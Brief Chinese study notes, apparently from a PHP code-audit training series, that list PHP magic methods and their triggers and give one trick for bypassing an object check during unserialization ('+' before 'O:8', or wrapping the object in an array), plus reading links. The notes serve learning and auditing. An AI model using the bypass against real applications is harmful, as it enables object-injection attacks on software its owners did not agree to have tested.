![image-20241020145927836](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20241020145927836.png?imageMogr2/format/webp)





## 红日安全审计







### day11

![image-20240924225059962](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240924225059962.png?imageMogr2/format/webp)





```c++
php可反序列化类型有String,Integer,Boolean,Null,Array,Object
    
数组字符串都可以存储对象，进行序列化处理。
    

```



![image-20240924225204585](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240924225204585.png?imageMogr2/format/webp)



再O:8前加+和使用数组存储绕过这里的对象判断





反序列化



```c++
__wakeup() //使用unserialize时触发
__sleep() //使用serialize时触发
__destruct() //对象被销毁时触发
__call() //在对象上下文中调用不可访问的方法时触发
__callStatic() //在静态上下文中调用不可访问的方法时触发
__get() //用于从不可访问的属性读取数据
__set() //用于将数据写入不可访问的属性
__isset() //在不可访问的属性上调用isset()或empty()触发  
__unset() //在不可访问的属性上使用unset()时触发
__toString() //把类当作字符串使用时触发
__invoke() //当脚本尝试将对象调用为函数时触发
```



![image-20240925122455512](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240925122455512.png?imageMogr2/format/webp)

```c++
字符串拼接，echo 等等输出对象名时候会把对象当作字符串，触发__toString
```



```c++
_get() 触发qing
```

![image-20240925122936843](https://inkblog-1304016053.cos.ap-hongkong.myqcloud.com/blog/image-20240925122936843.png?imageMogr2/format/webp)







## wait for look



### php反序列化



```c++
https://xz.aliyun.com/t/14667
```

```c++
https://xz.aliyun.com/t/5676#toc-7

```

```c++
https://xz.aliyun.com/t/1719?time__1311=n4%2BxniitG%3D0%3DDQK0QeDsX3ExmEpDcDGwxAh7ID
```

```c++
https://github.com/lu2ker/PHP-Code/
```
